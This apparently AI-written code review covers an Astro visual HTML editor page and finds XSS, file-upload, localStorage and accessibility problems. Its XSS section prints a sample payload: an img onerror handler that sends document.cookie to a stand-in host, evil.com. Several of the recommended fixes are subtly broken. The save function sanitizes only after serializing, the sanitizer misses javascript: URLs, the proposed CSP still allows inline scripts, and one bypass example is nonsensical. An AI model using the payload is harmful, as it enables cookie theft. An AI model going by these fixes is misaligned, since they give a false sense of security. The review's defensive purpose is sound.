# Code Review Report: HTML Editor Page

**File**: `/home/binhvuong/projects/binhvuongaiblog/src/pages/editor-html.astro`
**Reviewer**: Code Review Agent
**Date**: 2026-01-10
**Lines of Code**: ~1,975 lines

---

## Scope

- **Files Reviewed**: `src/pages/editor-html.astro`, `toolbinh/editor-html.astro` (duplicate)
- **Review Focus**: Security, performance, architecture, YAGNI/KISS/DRY, accessibility
- **Build Status**: ✅ Passing (9 hints, 0 errors)

---

## Overall Assessment

Visual HTML editor implementation with drag-drop functionality, layers panel, code view. Single 1,975-line Astro file mixing markup, styles, and JavaScript. Builds successfully but contains **critical security vulnerabilities** requiring immediate attention before production deployment.

**CRITICAL ISSUES COUNT: 3** ❌

---

## 🔴 Critical Issues

### 1. **XSS Vulnerability - innerHTML without Sanitization**

**Lines**: 1814, 1949-1953
**Severity**: CRITICAL
**Impact**: Attackers can execute arbitrary JavaScript

```javascript
// Line 1814 - User input directly to innerHTML
temp.innerHTML = code; // ❌ XSS risk

// Lines 1949-1953 - No sanitization before export
const clone = frameDoc.documentElement.cloneNode(true);
// ... direct export without validation
```

**Attack Vector**:

```html
<!-- User uploads HTML with malicious script -->
<img src="x" onerror="fetch('https://evil.com?cookie='+document.cookie)" />
```

**Required Fix**:

```javascript
// Use DOMParser instead of innerHTML
function sanitizeHTML(html) {
  const parser = new DOMParser();
  const doc = parser.parseFromString(html, "text/html");

  // Remove script tags, event handlers
  doc.querySelectorAll("script").forEach((el) => el.remove());
  const all = doc.querySelectorAll("*");
  all.forEach((el) => {
    Array.from(el.attributes).forEach((attr) => {
      if (attr.name.startsWith("on")) el.removeAttribute(attr.name);
    });
  });

  return doc.documentElement.outerHTML;
}

// Apply before using
temp.innerHTML = sanitizeHTML(code);
```

**Reference**: OWASP XSS Prevention Cheat Sheet

---

### 2. **Arbitrary File Upload without Validation**

**Lines**: 896, 1115-1125
**Severity**: CRITICAL
**Impact**: Malicious HTML/JS execution

```javascript
// Line 1122 - Weak validation
if (file && file.name.match(/\.html?$/i)) handleFile(file);
```

**Issues**:

- Extension check only (can be bypassed: `evil.html.txt.html`)
- No content-type verification
- No file size limit
- No content scanning

**Required Fix**:

```javascript
function validateHTMLFile(file) {
  // 1. File size limit (5MB)
  if (file.size > 5 * 1024 * 1024) {
    throw new Error("File too large (max 5MB)");
  }

  // 2. Verify MIME type
  if (!["text/html", "text/plain"].includes(file.type)) {
    throw new Error("Invalid file type");
  }

  // 3. Extension check (last occurrence)
  const ext = file.name.split(".").pop().toLowerCase();
  if (!["html", "htm"].includes(ext)) {
    throw new Error("Invalid extension");
  }

  return true;
}

// Use before reading
if (!validateHTMLFile(file)) return;
```

---

### 3. **localStorage Usage without Encryption**

**Lines**: 1087-1089, 1098-1110
**Severity**: HIGH
**Impact**: Sensitive data exposure, XSS persistence

```javascript
// Line 1088 - Unencrypted HTML storage
localStorage.setItem(AUTOSAVE_KEY, JSON.stringify(data));
```

**Issues**:

- No encryption for stored HTML
- XSS payloads persist across sessions
- No integrity validation on retrieval
- Size limit not handled (QuotaExceededError)

**Required Fix**:

```javascript
// 1. Add size limit check
function saveToLocalStorage(key, data) {
  try {
    const serialized = JSON.stringify(data);

    // Check size (5MB limit typical)
    if (serialized.length > 5 * 1024 * 1024) {
      showToast("Auto-save skipped: data too large", "warning");
      return false;
    }

    // Sanitize HTML before saving
    if (data.html) {
      data.html = sanitizeHTML(data.html);
    }

    localStorage.setItem(key, serialized);
    return true;
  } catch (e) {
    if (e.name === "QuotaExceededError") {
      showToast("Storage quota exceeded", "error");
    }
    return false;
  }
}

// 2. Validate on retrieval
function loadFromLocalStorage(key) {
  try {
    const item = localStorage.getItem(key);
    if (!item) return null;

    const data = JSON.parse(item);

    // Validate structure
    if (!data.timestamp || !data.fileName || !data.html) {
      throw new Error("Invalid data structure");
    }

    // Sanitize before using
    data.html = sanitizeHTML(data.html);

    return data;
  } catch (e) {
    console.error("Failed to load autosave:", e);
    localStorage.removeItem(key);
    return null;
  }
}
```

---

## ⚠️ High Priority Findings

### 4. **Content Security Policy Missing**

No CSP headers to prevent XSS execution.

**Fix**: Add to Astro config or headers:

```javascript
// astro.config.mjs
export default defineConfig({
  vite: {
    server: {
      headers: {
        "Content-Security-Policy":
          "default-src 'self'; " +
          "script-src 'self' 'unsafe-inline'; " +
          "style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; " +
          "img-src 'self' data: https:; " +
          "font-src 'self' https://fonts.gstatic.com;",
      },
    },
  },
});
```

---

### 5. **Unsafe execCommand Usage**

**Line**: 1582
**Impact**: Deprecated API, cross-browser issues

```javascript
frameDoc.execCommand(cmd, false, null); // Deprecated
```

**Fix**: Replace with modern clipboard/editing APIs or maintain own formatting state.

---

### 6. **Performance: 1,975 Lines in Single File**

**Violates**: KISS, maintainability
**Impact**: Hard to test, debug, maintain

**Recommendation**: Split into modules:

```
editor-html.astro          (200 lines - markup)
  ├── utils/sanitizer.js    (HTML sanitization)
  ├── utils/storage.js      (localStorage wrapper)
  ├── editor/layers.js      (layers panel logic)
  ├── editor/properties.js  (props panel logic)
  ├── editor/state.js       (undo/redo state)
  └── editor/iframe.js      (iframe interaction)
```

---

### 7. **Unused Function**

**Line**: 1097

```javascript
function checkAutoSave() { ... } // Never called
```

**Fix**: Call on page load or remove if YAGNI:

```javascript
// Add to init
window.addEventListener("DOMContentLoaded", () => {
  checkAutoSave(); // Check for recovery
});
```

---

### 8. **SVG ClassName Handling Fragility**

**Lines**: 1251-1254, 1467-1468
Good defensive code for SVG, but inconsistent.

**Fix**: Create helper:

```javascript
function getClassName(el) {
  return typeof el.className === "string"
    ? el.className
    : el.className?.baseVal || "";
}

function setClassName(el, value) {
  if (typeof el.className === "string") {
    el.className = value;
  } else {
    el.setAttribute("class", value);
  }
}
```

---

## 📋 Medium Priority Improvements

### 9. **No ARIA Labels**

Screen reader users cannot navigate editor effectively.

**Fix**: Add semantic HTML + ARIA:

```html
<div class="panel panel-left" role="navigation" aria-label="Layers panel">
  <button class="btn" aria-label="Undo last change" id="undoBtn">...</button>
  <input type="text" aria-label="Search layers" id="layerSearch" />
</div>
```

---

### 10. **No Keyboard Navigation for Layers**

Only mouse click supported.

**Fix**: Add arrow key navigation:

```javascript
layersList.addEventListener("keydown", (e) => {
  if (e.key === "ArrowDown" || e.key === "ArrowUp") {
    e.preventDefault();
    // Navigate to next/prev layer
  }
});
```

---

### 11. **Color Picker Accessibility**

No labels, keyboard support.

**Fix**:

```html
<label for="textColorPicker">Text Color</label>
<input type="color" id="textColorPicker" aria-label="Choose text color" />
```

---

### 12. **Error Handling Insufficient**

FileReader errors show generic message.

**Fix**:

```javascript
reader.onerror = (e) => {
  showLoading(false);
  const errorMsg =
    e.target.error?.name === "NotReadableError"
      ? "File cannot be read. Check permissions."
      : "File read error: " + (e.target.error?.message || "Unknown");
  showToast(errorMsg, "error");
};
```

---

### 13. **No Rate Limiting on Auto-save**

Rapid changes could spam localStorage writes.

**Current**: 2s debounce (line 1094) - adequate but no max frequency cap.

**Enhancement**:

```javascript
let lastSave = 0;
const MIN_SAVE_INTERVAL = 5000; // 5s minimum between saves

autoSaveTimer = setTimeout(() => {
  if (Date.now() - lastSave < MIN_SAVE_INTERVAL) return;
  // ... save logic
  lastSave = Date.now();
}, 2000);
```

---

### 14. **Duplicate File Exists**

`/toolbinh/editor-html.astro` is duplicate of `/src/pages/editor-html.astro`

**Fix**: Remove duplicate:

```bash
rm /home/binhvuong/projects/binhvuongaiblog/toolbinh/editor-html.astro
```

---

## ✨ Low Priority Suggestions

### 15. **Hardcoded Brand Logo URL**

Lines 15, 888, 916 repeat same URL.

**Fix**: Use Astro assets or config constant:

```javascript
const LOGO_URL = import.meta.env.PUBLIC_LOGO_URL || "https://...";
```

---

### 16. **Magic Numbers**

Constants like `MAX_UNDO = 50`, depth limit `6` lack justification.

**Enhancement**: Add comments explaining limits.

---

### 17. **window.open Popup Blocker**

Line 1876 - may be blocked by browsers.

**Alternative**: Use modal dialog instead:

```javascript
// Show code in modal instead of new tab
showCodeModal(html);
```

---

## ✅ Positive Observations

1. **Clean UI/UX Design**: Brand colors, dark mode, responsive
2. **Good State Management**: Undo/redo with stack (lines 1001-1002)
3. **Keyboard Shortcuts**: Ctrl+S, Ctrl+Z, Escape support
4. **Auto-save with Recovery**: Prevents data loss
5. **Device Preview**: Desktop/tablet/mobile responsive testing
6. **Layer Search**: Improves navigation for complex HTML
7. **Inline Editing**: Rich text toolbar for quick formatting
8. **Proper Event Cleanup**: Uses `removeAttribute` for selected state
9. **Toast Notifications**: Good UX feedback
10. **escapeHtml Helper**: Prevents display XSS (but not DOM XSS)

---

## Recommended Actions (Priority Order)

1. **CRITICAL** ❌ Implement HTML sanitization (DOMPurify recommended)
2. **CRITICAL** ❌ Add file upload validation (size, type, content)
3. **CRITICAL** ❌ Secure localStorage usage (encryption optional, validation required)
4. **HIGH** Add Content-Security-Policy headers
5. **HIGH** Replace deprecated execCommand API
6. **HIGH** Refactor into modular architecture
7. **MEDIUM** Add ARIA labels + keyboard navigation
8. **MEDIUM** Improve error handling specificity
9. **MEDIUM** Remove duplicate file in `/toolbinh/`
10. **LOW** Extract hardcoded URLs to config

---

## Security Checklist Before Production

- [ ] HTML sanitization library integrated (DOMPurify)
- [ ] File upload validation (type, size, content)
- [ ] CSP headers configured
- [ ] localStorage validation on retrieval
- [ ] Input validation on all text fields
- [ ] XSS testing performed
- [ ] OWASP Top 10 review completed
- [ ] Security audit by team/tool

---

## Metrics

- **Type Coverage**: N/A (vanilla JavaScript)
- **Test Coverage**: 0% (no tests found)
- **Linting Issues**: 9 hints (TypeScript suggestions)
- **Build Status**: ✅ Passing
- **Lines of Code**: 1,975 (1 file)
- **Cyclomatic Complexity**: High (single large function)

---

## Architecture Recommendations

### Current Structure (Anti-pattern)

```
editor-html.astro (1,975 lines)
  ├── HTML markup (100 lines)
  ├── CSS styles (900 lines)
  └── JavaScript logic (975 lines)
```

### Recommended Structure

```
src/pages/editor-html.astro (200 lines)
src/components/editor/
  ├── EditorLayout.astro
  ├── TopBar.astro
  ├── LayersPanel.astro
  ├── PropertiesPanel.astro
  └── Canvas.astro
src/lib/editor/
  ├── sanitizer.ts      // HTML sanitization
  ├── storage.ts        // localStorage wrapper
  ├── state.ts          // Undo/redo state
  ├── layers.ts         // Layer management
  ├── properties.ts     // Property editing
  ├── iframe.ts         // Iframe interaction
  └── types.ts          // TypeScript types
src/styles/
  └── editor.css        // Shared styles
```

**Benefits**:

- Testable modules
- Reusable components
- Type safety with TypeScript
- Easier code review
- Better performance (code splitting)

---

## Unresolved Questions

1. **User Authentication**: Should editor require login? (prevents anonymous malicious uploads)
2. **Rate Limiting**: Should there be server-side upload rate limits?
3. **File Storage**: Where are exported files stored? (browser only or server?)
4. **Multi-user**: Is collaborative editing planned? (affects architecture)
5. **Undo Stack Size**: Why MAX_UNDO=50? Based on memory constraints or UX?
6. **checkAutoSave**: Intended to be called? Or leftover from refactor?
7. **Deployment**: Will this be public-facing or internal tool?

---

## Conclusion

Well-designed visual editor with good UX, but **NOT READY FOR PRODUCTION** due to 3 critical security vulnerabilities. Primary concerns: XSS injection, unsafe file uploads, unvalidated localStorage. Requires immediate security hardening + architectural refactor for maintainability.

**Estimated Remediation Time**: 2-3 days for security fixes + 3-5 days for refactor.

**Risk Assessment**: 🔴 **HIGH RISK** - Do not deploy to production without security fixes.
